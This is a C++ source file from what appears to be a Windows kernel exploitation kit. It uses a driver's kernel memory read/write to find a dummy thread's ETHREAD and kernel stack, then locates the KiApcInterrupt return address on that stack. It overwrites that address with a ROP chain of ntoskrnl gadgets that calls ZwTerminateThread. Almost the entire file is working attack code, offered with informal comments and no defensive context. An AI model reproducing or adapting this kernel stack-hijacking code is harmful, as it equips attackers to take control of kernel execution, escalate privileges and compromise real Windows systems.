
#include "kit.h"

void Kit::ropreturn(UINT64 ntobase, UINT64 targetret, UINT64 threadhandle) {
	UINT64 zero = 0;
	UINT64 zwtermthread = ntobase + offsets.ZwTerminateThreadOffset; //old val was 6a64a0, should be around here for u too
	//reversed order. 
	
	driver.Write(targetret + 0x38, ntobase + offsets.GADGET_jmp_rax); //jmp rax old: 0x204816

	driver.Write(targetret + 0x30, ntobase + offsets.GADGET_ret); //ret old:  0x6f290c

	driver.Write(targetret + 0x28, zwtermthread); //zwtermthread

	driver.Write(targetret + 0x20, ntobase + offsets.GADGET_pop_rax_ret); //pop rax ret old: 0x6e7de4

	driver.Write(targetret + 0x18, zero); //pop rdx ret

	driver.Write(targetret + 0x10, ntobase + offsets.GADGET_pop_rdx_ret); //pop rdx ret old: 0x2eb647

	driver.Write(targetret + 0x8, threadhandle); //thread handle

	//this should work
	driver.Write(targetret, ntobase + offsets.GADGET_pop_rcx_ret); //pop rcx ret old: 0x258f5a
}




//helper functions


static DWORD WINAPI randomFunction(LPVOID lpParam) {
    return 0;
}

//Conner mg car create dummy thread code
HANDLE Kit::createdummyThread(void)
{
    HANDLE dummyThread = CreateThread(
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)randomFunction,
        NULL,
        CREATE_SUSPENDED,
        NULL
    );

    if (dummyThread == (HANDLE)-1)
    {
        goto exit;
    }
    else
    {
        return dummyThread;
    }
exit:
    return (HANDLE)-1;
}


UINT64 Kit::tidfinder(DWORD tid) {//finding ethread, then looking for the tid in this process.
    DWORD mypid = GetCurrentProcessId();
    UINT64 myprocess = getprocessbypid(mypid);

    UINT64 head = myprocess + offsets.EP_ThreadListHead;  //ep thread list head
    //printf("offset of ET_ThreadListEntry: %llx, ET_Ccid: %llx\n", offsets.ET_ThreadListEntry, offsets.ET_Cid);


    UINT64 currentflink;
    driver.Read(&currentflink, head, 0x8);


    //printf("debugging cause i suck at programming. myprocess head: %llx.\n my head : %llx\n, my flink: %llx", myprocess, head, currentflink);
    while (currentflink != head && currentflink != 0) {


        UINT64 ethread = currentflink - offsets.ET_ThreadListEntry; //get base of curent thread. 578 is thread list entry. 

        UINT64 currentid;

        driver.Read(&currentid, ethread + offsets.ET_Cid + 0x8, 0x8); //cid of thread
        //printf("lower debugger. currentid: %llx\n", currentid);

        if (currentid == (UINT64)tid) {
            return ethread;
        }
        driver.Read(&currentflink, currentflink, 0x8); //flink of thread 
    }
    return 0;
}

UINT64 Kit::stackbasefinder(UINT64 ethread) {
    //the ethread strcuture at 0x0 points to kthread struct
    //ktrhead 0x40 offset is stack base. 
    UINT64 stackbase;
    driver.Read(&stackbase, ethread + offsets.KT_StackBase, 0x8); //ethread 0x0 is at kthread structure on all builds.
    return stackbase;
}

UINT64 Kit::targetretaddress(UINT64 stackbase, UINT64 ntobase) {
    //this should find the return address of the apcinterrupt call so we can overwrite it on our stack. 
    //this is mostly safe? hasnt recked yet, ive had stack as low as 0x6000
    UINT64 kiBase = ntobase + offsets.KiApcInterruptBase;
    UINT64 kiEnd = kiBase + 0x500; //its stripped so just anything past kiApcInterrupt. might work. 

    UINT64 finalval = 0;

    //scanning differnetly now to see if its in apcinterrupt at all. 
    for (int i = 0x8; i < 0x5000; i += 0x8) {
        UINT64 stackval = 0;
        driver.Read(&stackval, stackbase - i, 0x8);


        if (stackval >= kiBase && stackval <= kiEnd) {
            finalval = stackbase - i;

            printf("[+] Found KiApcInterrupt return on stack at: 0x%llx\n", finalval);
            printf("[+] It Points to: nt!KiApcInterrupt+0x%llx (should be around 0x3ab?)\n", (stackval - kiBase)); //means we good
            break;
        }
    }
    return finalval;
}


void Kit::setuprop() {
    printf("Entering rop chain creation, spawning dummy thread.\n");

    HANDLE getthreadHandle = createdummyThread();
    printf("Thread handle: %llx\n", (UINT64)getthreadHandle); //compiler needs to shut it idc ab no stupid warning


    DWORD tid = GetThreadId(getthreadHandle);
    if (getthreadHandle == (HANDLE)-1)
    {
        printf("[-] Error! Couldn't create the thread. idk why lol, this has never happened to me.\n");
        return;
    }
    printf("[+] Created the \"dummy thread\"!\n");

    Sleep(50);

    UINT64 tidaddr = tidfinder(tid);
    printf("tid found (kthread/ethread that we will overwrite): %llx\n", tidaddr);

    UINT64 stackbase = stackbasefinder(tidaddr);
    printf("stack base of thread: %llx\n", stackbase);

    UINT64 ntobase = offsets.NTOSKRNLbase;
    printf("nroskrnlbase: %llx\n", ntobase);

    UINT64 targetret = targetretaddress(stackbase, ntobase);
    printf("target return address to overwrite: %llx\n", targetret);

    ropreturn(ntobase, targetret, (UINT64)getthreadHandle);
    ResumeThread(getthreadHandle);
    printf("thread ended and it worked :) \n");
}